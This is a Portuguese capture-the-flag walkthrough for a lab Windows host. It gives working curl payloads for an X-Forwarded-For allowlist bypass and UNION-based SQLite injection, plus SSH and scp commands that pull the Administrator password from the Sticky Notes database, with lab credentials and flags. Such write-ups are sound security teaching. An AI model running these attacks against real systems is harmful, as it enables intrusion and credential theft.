---
tags: [pentest, ctf, writeup, windows, sqli, sqlite, sticky-notes]
maquina: Robust
ip: 192.168.200.200
data: 2026-07-09
dificuldade: Média
---

# Walkthrough — Robust (192.168.200.200)

## Sumário da máquina

| Item | Detalhe |
|---|---|
| SO alvo | Windows (OpenSSH for Windows + servidor PHP embutido) |
| Portas abertas | 22 (SSH), 80 (HTTP), 7680 (pando-pub) |
| Vulnerabilidades exploradas | Bypass de restrição de IP via `X-Forwarded-For`, vazamento de conteúdo autenticado via `Location` header mal implementado, SQL Injection UNION-based (SQLite) |
| Credencial de usuário | `jeff` / `Mathsisfun123` (SSH) |
| Credencial de admin | `Administrator` / `MySupersecurePassword2112` (achada dentro do Sticky Notes do Windows) |
| Flag user | `c8e518026163ed9fea8d93c11bb69d57` |
| Flag root/admin | `121e475e7b961c96d3bc3e41f6d49549` |

> Este writeup assume que você está numa VPN conectada ao range (`tun0`) e que o alvo já está acessível. Todos os comandos abaixo rodam no Kali. Sempre que fizer sentido, indico também o que fazer pela **interface gráfica** (navegador) equivalente ao comando `curl`.

---

## Fase 1 — Reconhecimento (Nmap)

Primeiro descobrimos rapidamente quais portas estão abertas, depois fazemos um scan detalhado só nelas — isso economiza tempo porque o scan de versão (`-sV`) é lento se rodado em todas as 65535 portas de uma vez.

```bash
# Etapa 1: só descobrir portas abertas, o mais rápido possível
ports=$(nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.200.200 2>/dev/null | grep '^[0-9]' | cut -d'/' -f1 | tr '\n' ',' | sed 's/,$//')
echo "Portas: $ports"
```

**Por que cada flag:**
- `-p-` → varre todas as 65535 portas TCP, não só as top 1000 (correríamos o risco de perder a porta 7680).
- `--open` → mostra só portas abertas, corta ruído de "closed/filtered".
- `-T5 --min-rate=5000` → agressividade máxima de velocidade (justificável em lab isolado — nunca use isso contra alvo real de bug bounty sem estar ciente do risco de DoS).
- `-Pn` → pula o ping de descoberta de host. Muitos alvos bloqueiam ICMP e o nmap "acha" que o host está offline se você não usar isso.
- `-n` → pula resolução de DNS reverso, reduz latência.

Resultado: `22, 80, 7680`.

```bash
# Etapa 2: scan detalhado (versão de serviço + scripts padrão) só nessas 3 portas
nmap -p22,80,7680 -sC -sV -Pn -n -oN /tmp/nmap_192.168.200.200.txt 192.168.200.200
```

**Saída relevante:**
```
22/tcp   open  ssh        OpenSSH for_Windows_8.1 (protocol 2.0)
80/tcp   open  http       PHP cli server 5.5 or later (PHP 7.3.33)
| http-title: Site doesn't have a title
|_Requested resource was login.php
7680/tcp open  pando-pub?
```

**O que isso nos diz:**
- `OpenSSH for_Windows_8.1` → o alvo é **Windows** rodando o pacote OpenSSH nativo do Windows (não é Linux com SSH). Isso já antecipa que, mais pra frente, vamos lidar com `cmd.exe`, caminhos `C:\Users\...`, etc.
- `PHP cli server` → a aplicação web não está atrás de um Apache/Nginx real, é o servidor de desenvolvimento embutido do PHP (`php -S`). Isso é comum em labs e às vezes tem comportamentos "descuidados" (como veremos na Fase 3).
- O nmap já percebeu que qualquer request é redirecionado para `login.php` — ou seja, há um controle de acesso na aplicação.

---

## Fase 2 — Bypass da restrição de IP (`X-Forwarded-For`)

Acessando a raiz do site:

```bash
curl -sI http://192.168.200.200/
```

```
HTTP/1.1 302 Found
Location: login.php
```

Segue o redirect manualmente para `login.php`:

```bash
curl -si http://192.168.200.200/login.php
```

```
Your IP is not allowed to use this webservice. Only 10.10.10.x is allowed
```

**O que está acontecendo:** o código PHP de `login.php` provavelmente tem algo como:

```php
if (!preg_match('/^10\.10\.10\./', $_SERVER['REMOTE_ADDR'])) {
    die("Your IP is not allowed to use this webservice. Only 10.10.10.x is allowed");
}
```

O problema é que muitos devs, em vez de checar `REMOTE_ADDR` (o IP real da conexão TCP, que não podemos falsificar), checam o header HTTP `X-Forwarded-For` — que é pensado para ambientes atrás de proxy/load balancer, mas que **o cliente pode enviar com qualquer valor que quiser**, já que é só um header de texto na requisição.

**Exploração — pela linha de comando:**

```bash
curl -si http://192.168.200.200/login.php -H "X-Forwarded-For: 10.10.10.1"
```

Resultado: a página de login real (formulário HTML) aparece, com campos `user` e `password`.

**Exploração — pela interface gráfica (sem precisar de terminal):**

O navegador sozinho não te deixa adicionar headers customizados — precisa de uma extensão que intercepte a requisição antes dela sair. Passo a passo com a extensão **ModHeader** (mesma lógica serve pra "Header Editor" ou qualquer similar):

1. Instale a extensão **ModHeader** na Chrome Web Store ou no addons.mozilla.org (Firefox).
2. Clique no ícone da extensão na barra de ferramentas do navegador.
3. Na aba **Request headers**, clique em **"+ Add"**.
4. Preencha:
   - **Name:** `X-Forwarded-For`
   - **Value:** `10.10.10.1`
5. Confirme que o toggle/switch principal da extensão está **ligado** (verde) — se estiver cinza, o header não é enviado.
6. (Opcional, mas recomendado) Na engrenagem de configurações da regra, restrinja o **"Filter"/URL pattern** para `http://192.168.200.200/*`, assim o header só é enviado pra esse alvo e não vaza pra outros sites que você navegar na mesma aba.
7. Agora é só digitar `http://192.168.200.200/login.php` na barra de endereço e dar Enter — a extensão injeta o header em toda requisição saindo daquela aba, e a página de login real aparece em vez da mensagem de bloqueio.

> **Como confirmar que o header realmente foi enviado:** abra o **DevTools (F12) → aba Network**, clique na requisição pra `login.php` na lista, e olhe em **Headers → Request Headers**. Se `X-Forwarded-For: 10.10.10.1` aparecer lá, a extensão está funcionando.

> **Por que isso importa pro resto do writeup:** esse mesmo header (`X-Forwarded-For: 10.10.10.1`) precisa ir em **todas** as requisições daqui pra frente, incluindo os testes de SQL injection, porque a checagem de IP acontece em toda página da aplicação. Com a extensão ligada e o filtro configurado pro IP do alvo, isso já fica resolvido automaticamente pra qualquer página que você visitar nele.

---

## Fase 3 — Vazamento de conteúdo autenticado via `Location` header mal implementado

Aqui está o pulo do gato mais sutil da máquina. Testamos primeiro se dava pra fazer SQLi direto no formulário de login (usuário/senha) com os clássicos `' OR 1=1-- -`, `' UNION SELECT ...`, testes de tempo com `SLEEP()`, etc. **Nada funcionou** — toda tentativa retornava exatamente a mesma página "Invalid user or password", byte a byte idêntica. Isso indica que o campo de login está protegido (provavelmente com `prepared statements` ou escaping) e **não é o vetor certo**.

Ao invés de insistir no login, testamos o que acontece quando pedimos uma página que exige sessão autenticada, tipo `home.php`, sem estarmos logados:

```bash
curl -s http://192.168.200.200/home.php -H "X-Forwarded-For: 10.10.10.1" -D -
```

**Saída (resumida):**
```
HTTP/1.1 302 Found
Location: login.php

<!doctype html>
...
<h1>Manage Employees</h1>
...
<form method="get">
    <input type="hidden" name="action" value="search"/>
    <input type="text" name="first_name" value="">
    <input type="text" name="last_name" value="">
</form>
<table>...</table>
<p>Number of Employees: 10</p>
```

**Isso é um bug grave.** O código do desenvolvedor provavelmente é assim:

```php
if (!isset($_SESSION['logged_in'])) {
    header('Location: login.php');   // manda o navegador redirecionar
    // <-- FALTA UM exit; AQUI!
}
// ... resto da página continua executando normalmente
echo "<h1>Manage Employees</h1>";
```

O header `Location: login.php` diz ao **navegador** "vá para login.php", mas isso é só uma instrução — o script PHP no servidor **continua rodando até o fim** e manda todo o conteúdo da página protegida no corpo da resposta de qualquer forma. Um navegador comum nunca mostra isso pra você porque ele obedece o redirect antes de renderizar o corpo. Mas uma ferramenta como `curl` (que não segue redirect a menos que você peça com `-L`) recebe a resposta **inteira**, corpo incluso, e nós simplesmente ignoramos o redirect e lemos o HTML.

**Por que a extensão do Passo 2 (ModHeader) não é suficiente aqui:** ela resolve o header, mas o **navegador em si sempre obedece o redirect 302** automaticamente antes de te mostrar qualquer coisa na tela — você nunca vai ver o corpo vazado só de digitar a URL, mesmo com o header certo. Pra "pausar" a requisição antes do navegador seguir o redirect, você precisa de um proxy interceptador no meio do caminho: o **Burp Suite** (Community Edition, gratuita, já vem no Kali).

**Passo a passo com Burp Suite:**

1. Abra o Burp Suite → aba **Proxy** → **Intercept** → confirme que está **"Intercept is on"**.
2. Na mesma aba Proxy, vá em **Proxy settings** e confira que há um listener em `127.0.0.1:8080` (é o padrão).
3. Abra o navegador embutido do Burp: aba **Proxy → Intercept**, botão **"Open browser"** (ele já vem pré-configurado pra usar o proxy do Burp, então você não precisa mexer nas configurações de proxy do seu navegador principal).
4. Nesse navegador do Burp, acesse `http://192.168.200.200/home.php`.
5. A requisição vai ficar "presa" na aba **Intercept** do Burp, esperando você decidir o que fazer com ela. Antes de mandar (Forward), adicione a linha do header manualmente no corpo da requisição interceptada:
   ```
   X-Forwarded-For: 10.10.10.1
   ```
6. Em vez de simplesmente clicar em **Forward**, clique com o botão direito na requisição e escolha **"Send to Repeater"** (ou `Ctrl+R`).
7. Vá na aba **Repeater** e clique em **Send**.
8. **Aqui está o pulo do gato:** o Repeater do Burp **não segue redirects automaticamente** (a menos que você ligue essa opção manualmente nas configurações). Então, na aba de resposta à direita, você vai ver `HTTP/1.1 302 Found` no topo — mas rolando a tela pra baixo, o **HTML inteiro do `home.php` vazado** aparece logo depois, exatamente como o `curl` mostrou. Você pode inclusive clicar em **"Render"** (no canto da resposta) pra ver a página renderizada visualmente, como se fosse o navegador, só que sem ter seguido o redirect.

Encontramos assim a página `home.php` — um CRUD de funcionários ("Manage Employees") com um formulário de busca por `first_name` / `last_name` via GET. Esse formulário de busca é o alvo real da injeção SQL. **A partir daqui, todo o trabalho de SQLi da Fase 4 pode ser feito dentro dessa mesma aba do Repeater**, só editando a linha `GET /home.php?...` e clicando em Send de novo a cada tentativa — é mais rápido que ficar reescrevendo comandos `curl`.

---

## Fase 4 — SQL Injection UNION-based

### 4.1 — Confirmando que o campo é injetável e descobrindo o número de colunas

O parâmetro `first_name` é usado dentro de uma query SQL no backend, provavelmente assim:

```sql
SELECT id, first_name, last_name, birth_date FROM emps WHERE first_name = '$first_name' AND last_name = '$last_name'
```

Uma UNION-based SQLi funciona **anexando uma segunda consulta** à primeira usando o operador `UNION SELECT`. Para isso funcionar, a segunda consulta precisa ter **exatamente o mesmo número de colunas** que a primeira. Por isso o primeiro passo é sempre descobrir esse número, testando incrementalmente com `NULL` (que é compatível com qualquer tipo de dado):

```bash
for i in 1 2 3 4 5 6; do
  cols=$(python3 -c "print(','.join(['NULL']*$i))")
  echo "== $i colunas =="
  curl -s "http://192.168.200.200/home.php" -G \
    --data-urlencode "action=search" \
    --data-urlencode "first_name=zzz' UNION SELECT $cols-- -" \
    --data-urlencode "last_name=" \
    -H "X-Forwarded-For: 10.10.10.1" -b /tmp/cookies.txt | grep -iE "Number of Employees|<tr>"
done
```

**Explicando o payload peça por peça:**

| Parte | Função |
|---|---|
| `zzz` | Um valor de `first_name` que certamente não existe, pra garantir que a query original (`WHERE first_name='zzz'`) não retorne nenhuma linha real — assim só enxergamos as linhas que **nós** injetamos via UNION. |
| `'` | Fecha a aspas simples que o PHP abriu ao montar a query (`WHERE first_name = '`). A partir daqui, tudo que vem é interpretado como SQL puro, não mais como um valor de string. |
| `UNION SELECT NULL,NULL,NULL,NULL` | Anexa uma segunda consulta cujo resultado é combinado com o da primeira. Testamos de 1 a 6 colunas até achar o número certo. |
| `-- -` | `--` é comentário em SQL (o espaço depois é obrigatório em alguns bancos). Isso comenta fora o resto da query original que o PHP colou depois do nosso input (no caso, `AND last_name = '...'`), evitando erro de sintaxe. |
| `--data-urlencode` | Faz o curl escapar corretamente aspas, espaços e `&` para irem na URL sem quebrar o parsing HTTP. |

**Resultado:** com **4 colunas**, a query parou de dar erro silencioso e retornou uma linha (com valores `NULL`, invisíveis na tabela HTML). Confirmamos a tabela original tem 4 colunas: `id, first_name, last_name, birth_date`.

### 4.2 — Mapeando quais colunas aparecem na tela

Colocamos um valor de teste em cada posição para ver qual delas o HTML realmente exibe (colunas puramente numéricas às vezes não aceitam string, e nem toda posição é impressa na página):

```bash
curl -s "http://192.168.200.200/home.php" -G \
  --data-urlencode "action=search" \
  --data-urlencode "first_name=zzz' UNION SELECT 1,'COL2','COL3','COL4'-- -" \
  --data-urlencode "last_name=" \
  -H "X-Forwarded-For: 10.10.10.1" -b /tmp/cookies.txt | grep -A2 '<tr><th'
```

**Saída:**
```html
<tr><th scope="row">1</th><td>COL2</td><td>COL3</td><td>COL4</td>...
```

Confirmado: colunas 2, 3 e 4 (as de tipo texto) aparecem na tela como "Nome", "Sobrenome" e "Data de Nascimento". A coluna 1 (`id`) é usada internamente mas não afeta a exibição — colocamos `1` fixo nela por simplicidade.

### 4.3 — Identificando o banco de dados (fingerprint)

Antes de sair extraindo dados, é importante saber qual é o SGBD por trás, porque a sintaxe de "listar tabelas" muda entre MySQL, PostgreSQL, MSSQL e SQLite. Tentamos várias funções de fingerprint típicas de cada banco:

```bash
tests=(
"1,DB_NAME(),'C','D'"            # MSSQL
"1,@@version,'C','D'"            # MySQL
"1,sqlite_version(),'C','D'"     # SQLite
"1,SYSTEM_USER,'C','D'"          # MSSQL
"1,current_database(),'C','D'"   # PostgreSQL
)
for t in "${tests[@]}"; do
  curl -s "http://192.168.200.200/home.php" -G \
    --data-urlencode "action=search" \
    --data-urlencode "first_name=zzz' UNION SELECT $t-- -" \
    --data-urlencode "last_name=" \
    -H "X-Forwarded-For: 10.10.10.1" -b /tmp/cookies.txt | grep -A1 '<tr><th'
done
```

Só `sqlite_version()` retornou algo (`3.28.0`) — as outras deram página vazia (a função não existe naquele SGBD, o que gera erro interno e a query simplesmente não retorna linha nenhuma, sem mensagem de erro visível, já que a aplicação suprime erros).

**Conclusão:** o backend usa **SQLite 3.28.0** — banco baseado em arquivo, sem usuários/permissões como MySQL, e com sua própria tabela de metadados chamada `sqlite_master`.

### 4.4 — Listando as tabelas do banco

No SQLite, o equivalente ao `information_schema.tables` do MySQL é a tabela especial `sqlite_master`:

```bash
curl -s "http://192.168.200.200/home.php" -G \
  --data-urlencode "action=search" \
  --data-urlencode "first_name=zzz' UNION SELECT 1,group_concat(name),'C','D' FROM sqlite_master WHERE type='table'-- -" \
  --data-urlencode "last_name=" \
  -H "X-Forwarded-For: 10.10.10.1" -b /tmp/cookies.txt | grep -A1 '<tr><th'
```

**Por que `group_concat(name)`:** a página só mostra **uma linha** por vez (a query original limita o resultado). Se listássemos as tabelas com `SELECT name FROM sqlite_master` teríamos uma linha por tabela e só veríamos a primeira. `group_concat()` é a função do SQLite equivalente ao `GROUP_CONCAT` do MySQL — concatena todos os resultados numa única string separada por vírgula, contornando esse limite de "uma linha só".

**Resultado:**
```
sqlite_sequence, qualifications, terms, class_lists, staffing_plan, emps, employees
```

### 4.5 — Descobrindo as colunas da tabela `employees`

`employees` chama atenção pelo nome (parece guardar login de funcionário). Para listar as colunas de uma tabela específica no SQLite, usamos a pragma table `pragma_table_info()`:

```bash
curl -s "http://192.168.200.200/home.php" -G \
  --data-urlencode "action=search" \
  --data-urlencode "first_name=zzz' UNION SELECT 1,group_concat(name),'C','D' FROM pragma_table_info('employees')-- -" \
  --data-urlencode "last_name=" \
  -H "X-Forwarded-For: 10.10.10.1" -b /tmp/cookies.txt | grep -A1 '<tr><th'
```

**Resultado:** `id, first_name, last_name, password` — bingo, tem uma coluna `password` em texto puro.

### 4.6 — Extraindo as credenciais

```bash
curl -s "http://192.168.200.200/home.php" -G \
  --data-urlencode "action=search" \
  --data-urlencode "first_name=zzz' UNION SELECT id,first_name,last_name,password FROM employees-- -" \
  --data-urlencode "last_name=" \
  -H "X-Forwarded-For: 10.10.10.1" -b /tmp/cookies.txt | grep '<tr><th'
```

**Resultado:**
```html
<tr><th>1</th><td>Jeff</td><td>Hills</td><td>Mathsisfun123</td>...
```

Credencial encontrada: **usuário `Jeff Hills`, senha `Mathsisfun123`**. Como só existe 1 empregado cadastrado (confirmamos com `SELECT 1,count(*),'C','D' FROM employees`), essa é claramente a credencial de SSH que buscamos.

**Pela interface gráfica:** como vimos na Fase 3, o navegador puro (mesmo com ModHeader) não serve aqui porque ele segue o 302 e nunca mostra o corpo vazado — então todo esse processo de SQLi (4.1 a 4.6) é feito **dentro do Burp Repeater**, do jeito que ficou montado no final da Fase 3:

1. Na aba **Repeater**, edite a primeira linha da requisição para incluir os parâmetros GET, por exemplo:
   ```
   GET /home.php?action=search&first_name=zzz' UNION SELECT id,first_name,last_name,password FROM employees-- -&last_name= HTTP/1.1
   ```
2. Selecione o payload que você acabou de digitar (a parte depois de `first_name=`) e aperte **`Ctrl+U`** — é o atalho do Burp pra **URL-encode selection**. Isso transforma `'`, espaços e `-` conflitantes em `%27`, `%20` etc. automaticamente, sem você ter que fazer isso na mão feito fizemos com `--data-urlencode` no curl.
3. Clique em **Send** e leia a resposta na aba **Response**, procurando pela tabela HTML (`<tr><th scope="row">`) — dá pra usar `Ctrl+F` dentro da própria resposta do Burp pra achar rápido.
4. Pra iterar mais rápido (por exemplo testando 1 a 6 colunas na Fase 4.1), você pode clicar direito na aba do Repeater e escolher **"Duplicate tab"**, mantendo um histórico de cada tentativa lado a lado — ou simplesmente editar a URL e mandar de novo, o Burp guarda o histórico de requisições/respostas daquela aba no painel à esquerda pra você comparar depois.

---

## Fase 5 — Acesso via SSH

O usuário no banco é "Jeff Hills", mas o login de sistema geralmente é o primeiro nome ou uma variação. Testamos algumas opções:

```bash
for u in jeff jhills jeff.hills Jeff "Jeff Hills"; do
  echo "== $u =="
  timeout 8 sshpass -p 'Mathsisfun123' ssh -o StrictHostKeyChecking=no "$u@192.168.200.200" "whoami" 2>&1 | tail -1
done
```

`jeff` funcionou:
```
robust\jeff
```

**Login definitivo:**
```bash
sshpass -p 'Mathsisfun123' ssh -o StrictHostKeyChecking=no jeff@192.168.200.200
```

> **Nota de sintaxe:** como o alvo é Windows, o shell remoto é `cmd.exe`, não `bash`. Isso significa: use `&&` ou `&` para encadear comandos (não `;`), use `dir` no lugar de `ls`, e caminhos usam `\` e letras de unidade (`C:\`).

**Flag de usuário:**
```bash
sshpass -p 'Mathsisfun123' ssh -o StrictHostKeyChecking=no jeff@192.168.200.200 "type C:\Users\jeff\Desktop\*.txt"
```
```
c8e518026163ed9fea8d93c11bb69d57
```

---

## Fase 6 — Escalação para Administrator via Sticky Notes

O enunciado do lab menciona "Sticky Notes database". Isso não é nada relacionado ao site — é o **aplicativo nativo do Windows 10 "Sticky Notes"** (aquele bloco de notas amarelo que fica na área de trabalho). Ele guarda todas as notas dentro de um arquivo **SQLite** chamado `plum.sqlite`, localizado em:

```
C:\Users\<usuario>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite
```

É extremamente comum, em ambientes reais e em labs, usuários anotarem senhas "temporárias" nesse app achando que é um lugar seguro/privado. Por isso virou uma técnica clássica de pós-exploração em máquinas Windows.

### 6.1 — Confirmando que o app está instalado

```bash
sshpass -p 'Mathsisfun123' ssh -o StrictHostKeyChecking=no jeff@192.168.200.200 "dir C:\Users\jeff\AppData\Local\Packages\ /b"
```

Na lista de pastas retornada, aparece `Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe` — confirma que o app está instalado e o usuário `jeff` o utilizou.

### 6.2 — Localizando o arquivo do banco

```bash
sshpass -p 'Mathsisfun123' ssh -o StrictHostKeyChecking=no jeff@192.168.200.200 "dir /s /b C:\Users\jeff\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe"
```

Entre os arquivos, aparecem:
```
...\LocalState\plum.sqlite
...\LocalState\plum.sqlite-shm
...\LocalState\plum.sqlite-wal
```

> `.sqlite-wal` é o **Write-Ahead Log** — mudanças recentes que ainda não foram "commitadas" no arquivo principal `.sqlite`. Em alguns casos os dados mais recentes só existem no `.wal`, então vale sempre baixar os três arquivos juntos.

### 6.3 — Baixando o arquivo via SCP

Ao usar `scp` contra um servidor OpenSSH do Windows, o caminho `C:\...` com barra invertida costuma dar erro (`No such file or directory`) porque o cliente scp interpreta `\` como caractere de escape. A solução é usar **barra normal** com a letra do drive prefixada por `/`:

```bash
sshpass -p 'Mathsisfun123' scp -o StrictHostKeyChecking=no \
  "jeff@192.168.200.200:/C:/Users/jeff/AppData/Local/Packages/Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe/LocalState/plum.sqlite" .
```

### 6.4 — Abrindo o banco e lendo as notas

```bash
sqlite3 plum.sqlite ".tables"
```
```
Media  Note  Stroke  StrokeMetadata  SyncState  UpgradedNote  User
```

A tabela `Note` guarda o texto de cada nota na coluna `Text`:

```bash
sqlite3 plum.sqlite "SELECT Id, Text FROM Note;"
```

**Resultado:**
```
\id=0d4b8d2c-... Credentials:
\id=a6c52b67-... Administrator:MySupersecurePassword2112
```

O usuário `jeff` literalmente anotou a senha do Administrador numa nota adesiva do Windows.

**Pela interface gráfica (alternativa sem linha de comando):** se você tivesse uma sessão RDP/gráfica no alvo em vez de só SSH, bastaria abrir o próprio app **Sticky Notes** já logado como `jeff` e ler a nota diretamente na tela — o SQLite é só o "por trás dos panos" de onde o app carrega o que exibe.

---

## Fase 7 — Confirmando acesso de Administrator

```bash
sshpass -p 'MySupersecurePassword2112' ssh -o StrictHostKeyChecking=no Administrator@192.168.200.200 "whoami && hostname"
```
```
robust\administrator
ROBUST
```

**Flag de administrador:**
```bash
sshpass -p 'MySupersecurePassword2112' ssh -o StrictHostKeyChecking=no Administrator@192.168.200.200 "type C:\Users\Administrator\Desktop\*.txt"
```
```
121e475e7b961c96d3bc3e41f6d49549
```

---

## Linha do tempo do ataque (resumo)

```
XFF bypass (login.php) → home.php vaza conteúdo mesmo com 302 → SQLi UNION no campo first_name
   → fingerprint SQLite → sqlite_master lista tabelas → tabela "employees" tem senha em texto puro
   → SSH como jeff → plum.sqlite (Sticky Notes) → senha do Administrator em texto puro na nota
   → SSH como Administrator → flags user + admin capturadas
```

## Lições para reaproveitar em outras máquinas

1. **Sempre teste o header `X-Forwarded-For`** (e também `X-Real-IP`, `X-Client-IP`, `X-Originating-IP`) quando uma aplicação bloquear por IP — é um controle de acesso baseado em algo que o cliente controla livremente.
2. **Nunca confie que um `302 Found` significa "sem acesso".** Sempre baixe o corpo completo da resposta (com `curl -s`, sem `-L`, ou pelo Burp Repeater) — desenvolvedores esquecem `exit;`/`return` depois de `header('Location: ...')` com muita frequência.
3. Quando um UNION-based SQLi não retorna erro nem sucesso óbvio, **teste closing patterns comuns primeiro** no campo mais "burro" da aplicação (formulário de busca, filtro, listagem) antes de insistir no formulário de login, que costuma ser o mais protegido.
4. **`NULL` é seu amigo para descobrir o número de colunas** — é compatível com qualquer tipo, então nunca quebra por incompatibilidade de tipo, só por número errado de colunas.
5. Ao suspeitar do SGBD, teste funções de fingerprint específicas de cada motor (`sqlite_version()`, `@@version`, `version()`, `DB_NAME()`) — a que não der erro (isto é, retornar uma linha) revela o motor.
6. Em Windows, **sempre olhe dentro de `AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_*\LocalState\plum.sqlite`** — é surpreendentemente comum achar credenciais anotadas ali.
7. Ao usar `scp` contra OpenSSH-for-Windows, **troque `\` por `/` e prefixe a letra do drive com uma barra** (`/C:/Users/...`) para evitar erro de parsing de caminho.
